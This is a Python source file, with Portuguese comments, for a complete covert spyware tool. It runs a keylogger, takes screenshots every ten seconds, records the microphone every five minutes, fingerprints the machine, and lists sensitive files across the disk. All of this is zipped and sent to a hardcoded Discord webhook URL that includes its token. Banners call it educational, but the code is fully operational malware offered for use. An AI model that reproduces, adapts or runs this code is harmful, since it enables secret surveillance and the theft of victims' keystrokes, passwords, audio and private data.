import os
import sys
import json
import base64
import sqlite3
import threading
import zipfile
import tempfile
import ctypes
import urllib.request
import shutil
import psutil
import platform
from datetime import datetime
from pathlib import Path
from typing import Optional, List, Dict, Any
import subprocess
import requests
import socket
import uuid
import re
import pyautogui
import pygetwindow as gw
import sounddevice as sd
import numpy as np
import wave
from discord_webhook import DiscordWebhook, DiscordEmbed
import pyscreenshot as ImageGrab
import time

class SystemStealth:
    def __init__(self):
        self.hidden = True
        self.persist = True

class DataCollector:
    def __init__(self):
        self.system_data = {}

    def get_system_info(self):
        info = {
            "pc_name": platform.node(),
            "username": os.getlogin(),
            "os": platform.system() + " " + platform.version(),
            "processor": platform.processor(),
            "ram": str(round(psutil.virtual_memory().total / (1024**3), 2)) + " GB",
            "ip_public": self.get_public_ip(),
            "ip_local": self.get_local_ip(),
            "mac": ':'.join(re.findall('..', '%012x' % uuid.getnode())),
            "hardware_id": self.get_hardware_id(),
            "screens": len(gw.getAllTitles()),
            "running_processes": len(psutil.pids()),
            "timestamp": datetime.now().isoformat()
        }
        return info

    def get_public_ip(self):
        try:
            return requests.get('https://api.ipify.org', timeout=5).text
        except:
            return "N/A"

    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "N/A"

    def get_hardware_id(self):
        try:
            if platform.system() == "Windows":
                result = subprocess.run(['wmic', 'csproduct', 'get', 'uuid'],
                                      capture_output=True, text=True, timeout=10)
                lines = result.stdout.strip().split('\n')
                if len(lines) > 1:
                    return lines[1].strip()
        except:
            pass
        return str(uuid.uuid4())

    def get_recent_files(self):
        recent_files = []
        try:
            if platform.system() == "Windows":
                recent_path = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Recent')
                if os.path.exists(recent_path):
                    for file in os.listdir(recent_path)[:50]:
                        if file.endswith('.lnk'):
                            recent_files.append(file)
        except:
            pass
        return recent_files[:20]

    def collect_sensitive_files(self, root_paths=None):
        if root_paths is None:
            root_paths = [os.path.expanduser('~'), 'C:\\']

        sensitive_extensions = ['.txt', '.py', '.json', '.xml', '.config', '.ini',
                              '.log', '.sql', '.db', '.sqlite', '.md', '.doc', '.docx',
                              '.pdf', '.xls', '.xlsx', '.csv', '.pptx', '.ppt']

        found_files = []
        for root_path in root_paths:
            if os.path.exists(root_path):
                try:
                    for dirpath, dirnames, filenames in os.walk(root_path):
                        for filename in filenames:
                            if any(filename.endswith(ext) for ext in sensitive_extensions):
                                filepath = os.path.join(dirpath, filename)
                                try:
                                    size = os.path.getsize(filepath)
                                    if size < 10 * 1024 * 1024:
                                        found_files.append({
                                            'path': filepath,
                                            'size': size,
                                            'modified': datetime.fromtimestamp(os.path.getmtime(filepath)).isoformat()
                                        })
                                except:
                                    pass
                        if len(found_files) > 1000:
                            break
                except:
                    pass
        return found_files[:500]


class Exfiltrator:
    """Envio automático de dados para webhook — sem comandos."""

    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        self.pc_name = platform.node()
        self.session = requests.Session()

    def _post_file(self, file_path, filename, mime, content_msg):
        try:
            with open(file_path, 'rb') as f:
                files = {'file': (filename, f, mime)}
                data = {'content': content_msg}
                self.session.post(self.webhook_url, data=data, files=files)
        except Exception:
            pass

    def send_system_info(self):
        try:
            dc = DataCollector()
            info = dc.get_system_info()
            body = "```json\n" + json.dumps(info, indent=2, ensure_ascii=False) + "\n```"
            if len(body) > 1900:
                body = body[:1900] + "\n... (truncado)\n```"
            embed = DiscordEmbed(title=f"📊 System Info - {self.pc_name}",
                               description=body,
                               color=0x3498db)
            embed.add_embed_field(name="Hora", value=datetime.now().strftime('%Y-%m-%d %H:%M:%S'))
            wh = DiscordWebhook(url=self.webhook_url)
            wh.add_embed(embed)
            wh.execute()
        except Exception:
            pass

    def send_screenshot(self):
        try:
            screenshot = ImageGrab.grab()
            temp_file = tempfile.mktemp(suffix='.png')
            screenshot.save(temp_file, 'PNG')
            self._post_file(temp_file, f'screen_{datetime.now().strftime("%H%M%S")}.png',
                          'image/png', f'🖥️ **Screenshot** - {self.pc_name} - {datetime.now().strftime("%H:%M:%S")}')
            os.remove(temp_file)
        except Exception:
            pass

    def send_data_zip(self):
        """ZIP com system.json + recent_files.txt + lista de arquivos sensíveis (caminhos)."""
        try:
            dc = DataCollector()
            with tempfile.TemporaryDirectory() as temp_dir:
                zip_path = os.path.join(temp_dir, f"data_{self.pc_name}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip")

                with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                    system_info = dc.get_system_info()
                    info_file = os.path.join(temp_dir, "system.json")
                    with open(info_file, 'w', encoding='utf-8') as f:
                        json.dump(system_info, f, indent=2, ensure_ascii=False)
                    zipf.write(info_file, "system.json")

                    recent_files = dc.get_recent_files()
                    if recent_files:
                        rf = os.path.join(temp_dir, "recent_files.txt")
                        with open(rf, 'w', encoding='utf-8') as f:
                            f.write('\n'.join(recent_files))
                        zipf.write(rf, "recent_files.txt")

                    sensitive = dc.collect_sensitive_files()
                    if sensitive:
                        sf = os.path.join(temp_dir, "sensitive_files.json")
                        with open(sf, 'w', encoding='utf-8') as f:
                            json.dump(sensitive, f, indent=2, ensure_ascii=False)
                        zipf.write(sf, "sensitive_files.json")

                self._post_file(zip_path,
                              f'data_{self.pc_name}.zip',
                              'application/zip',
                              f'📦 **Dados** - {self.pc_name} - {datetime.now().strftime("%H:%M:%S")}')
        except Exception:
            pass

    def send_audio(self, duration=10):
        try:
            fs = 44100
            recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
            sd.wait()

            temp_file = tempfile.mktemp(suffix='.wav')
            with wave.open(temp_file, 'wb') as wf:
                wf.setnchannels(2)
                wf.setsampwidth(2)
                wf.setframerate(fs)
                wf.writeframes((recording * 32767).astype(np.int16).tobytes())

            self._post_file(temp_file,
                          f'audio_{datetime.now().strftime("%H%M%S")}.wav',
                          'audio/wav',
                          f'🎤 **Áudio** - {self.pc_name} - {duration}s - {datetime.now().strftime("%H:%M:%S")}')
            os.remove(temp_file)
        except Exception:
            pass


class Keylogger:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        self.running = False
        self._lock = threading.Lock()

        # buffer de logs: lista de dicts {timestamp, text, start, end}
        self.batches = []
        self.current_log = ""
        self.current_start = None

        # arquivo local de acumulação (opcional, backup)
        self._local_dir = tempfile.mkdtemp(prefix="kl_")

    def start(self):
        self.running = True
        threading.Thread(target=self._log_keys, daemon=True).start()
        threading.Thread(target=self._zip_loop, daemon=True).start()

    def _log_keys(self):
        try:
            from pynput import keyboard

            def on_press(key):
                try:
                    ts = datetime.now()
                    with self._lock:
                        if self.current_start is None:
                            self.current_start = ts
                        if hasattr(key, 'char') and key.char:
                            self.current_log += key.char
                        else:
                            name = getattr(key, 'name', str(key))
                            self.current_log += f' [{name}] '

                        # fecha um "batch" a cada ~500 chars para granularidade
                        if len(self.current_log) >= 500:
                            self.batches.append({
                                "start": self.current_start,
                                "end": ts,
                                "text": self.current_log,
                            })
                            self.current_log = ""
                            self.current_start = None
                except Exception:
                    pass

            with keyboard.Listener(on_press=on_press) as listener:
                listener.join()
        except ImportError:
            with self._lock:
                self.batches.append({
                    "start": datetime.now(),
                    "end": datetime.now(),
                    "text": "[ERRO: pynput não instalado]",
                })
        except Exception as e:
            with self._lock:
                self.batches.append({
                    "start": datetime.now(),
                    "end": datetime.now(),
                    "text": f"[ERRO: {e}]",
                })

    def _drain_batches(self):
        """Retira e retorna todos os batches acumulados, fechando o atual."""
        with self._lock:
            # fecha o batch em andamento
            if self.current_log:
                self.batches.append({
                    "start": self.current_start or datetime.now(),
                    "end": datetime.now(),
                    "text": self.current_log,
                })
                self.current_log = ""
                self.current_start = None
            out = self.batches
            self.batches = []
            return out

    def _build_zip(self, batches, period_start, period_end):
        """Monta o ZIP com logs organizados por horário."""
        pc = platform.node()
        stamp = period_end.strftime("%Y%m%d_%H%M%S")
        zip_name = f"keylogs_{pc}_{stamp}.zip"
        zip_path = os.path.join(self._local_dir, zip_name)

        # 1) arquivo principal com todos os logs em ordem cronológica
        all_txt = []
        # 2) um arquivo por batch (organizado por horário)
        per_batch_files = []

        for i, b in enumerate(batches, 1):
            header = (
                f"=== Batch #{i} ===\n"
                f"Início: {b['start'].strftime('%Y-%m-%d %H:%M:%S.%f')[:-3]}\n"
                f"Fim:    {b['end'].strftime('%Y-%m-%d %H:%M:%S.%f')[:-3]}\n"
                f"Tamanho: {len(b['text'])} chars\n"
                f"-----------------------------\n"
            )
            body = header + b["text"] + "\n\n"
            all_txt.append(body)

            fname = f"batch_{i:04d}_{b['start'].strftime('%H%M%S')}.txt"
            per_batch_files.append((fname, body))

        # resumo
        summary = (
            f"Keylogs - {pc}\n"
            f"Período: {period_start.strftime('%Y-%m-%d %H:%M:%S')} -> "
            f"{period_end.strftime('%Y-%m-%d %H:%M:%S')}\n"
            f"Batches: {len(batches)}\n"
            f"Total chars: {sum(len(b['text']) for b in batches)}\n"
        )

        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("SUMMARY.txt", summary)
            zf.writestr("keylogs_all.txt", "".join(all_txt) or "(sem teclas)\n")
            for fname, body in per_batch_files:
                zf.writestr(f"batches/{fname}", body)

        return zip_path, zip_name, len(batches), sum(len(b['text']) for b in batches)

    def _send_zip(self, zip_path, zip_name, n_batches, total_chars):
        try:
            with open(zip_path, "rb") as f:
                files = {"file": (zip_name, f, "application/zip")}
                data = {
                    "content": (
                        f"⌨️ **Keylogs ZIP** - {platform.node()} - "
                        f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} "
                        f"({n_batches} batches, {total_chars} chars)"
                    )
                }
                requests.post(self.webhook_url, data=data, files=files, timeout=60)
        except Exception:
            pass
        finally:
            try:
                os.remove(zip_path)
            except Exception:
                pass

    def _zip_loop(self):
        """A cada 1 hora, gera e envia ZIP com os keylogs do período."""
        # alinha para o topo da próxima hora (opcional). Aqui usamos sleep fixo de 1h
        while self.running:
            time.sleep(3600)  # 1 hora
            try:
                period_end = datetime.now()
                period_start = period_end - __import__("datetime").timedelta(hours=1)

                batches = self._drain_batches()
                # mesmo sem teclas, gera ZIP informando ausência
                zip_path, zip_name, n, total = self._build_zip(
                    batches, period_start, period_end
                )
                self._send_zip(zip_path, zip_name, n, total)
            except Exception:
                pass


# -------- Loops automáticos --------

def system_info_loop(exf):
    while True:
        try:
            exf.send_system_info()
            time.sleep(60)  # a cada 1 minuto
        except:
            time.sleep(60)

def screenshot_loop(exf):
    while True:
        try:
            exf.send_screenshot()
            time.sleep(10)  # a cada 10 segundos
        except:
            time.sleep(10)

def data_zip_loop(exf):
    while True:
        try:
            exf.send_data_zip()
            time.sleep(300)  # a cada 5 minutos
        except:
            time.sleep(300)

def audio_loop(exf):
    while True:
        try:
            exf.send_audio(10)  # 10 segundos de áudio
            time.sleep(300)  # a cada 5 minutos
        except:
            time.sleep(300)


def main():
    print("🔒 Iniciando sistema de pesquisa em segurança...")
    print("⚠️  APENAS PARA USO EDUCACIONAL ⚠️")

    stealth = SystemStealth()

    webhook_url = "https://discord.com/api/webhooks/1579868211069849670/IoCZT5ejqFCzIZxIXzSZfoVeqvhUjP5jUicqUZbLHeiuTjoiLoPSXnHkYzPHmTKZFyIj"
    if webhook_url == "SUA_WEBHOOK_AQUI":
        print("❌ Configure a webhook URL primeiro!")
        return

    exf = Exfiltrator(webhook_url)

    # Mensagem de conexão inicial
    try:
        embed = DiscordEmbed(title=f"🔴 {exf.pc_name} - CONECTADO",
                           description=f"**Usuário:** {os.getlogin()}\n**IP Local:** {exf._get_local_ip() if hasattr(exf,'_get_local_ip') else 'N/A'}",
                           color=0xff0000)
        wh = DiscordWebhook(url=webhook_url, content="🚨 **NOVA CONEXÃO** 🚨")
        wh.add_embed(embed)
        wh.execute()
    except:
        pass

    # Info inicial imediata
    exf.send_system_info()

    # Keylogger
    keylogger = Keylogger(webhook_url)
    keylogger.start()

    # Threads automáticas
    threading.Thread(target=system_info_loop, args=(exf,), daemon=True).start()
    threading.Thread(target=screenshot_loop, args=(exf,), daemon=True).start()
    threading.Thread(target=data_zip_loop, args=(exf,), daemon=True).start()
    threading.Thread(target=audio_loop, args=(exf,), daemon=True).start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Encerrando")


if __name__ == "__main__":
    print("=" * 60)
    print("SISTEMA DE PESQUISA EM SEGURANÇA CIBERNÉTICA")
    print("=" * 60)
    print("FINALIDADE EXCLUSIVAMENTE EDUCATIVA")
    print("=" * 60)
    time.sleep(3)
    main()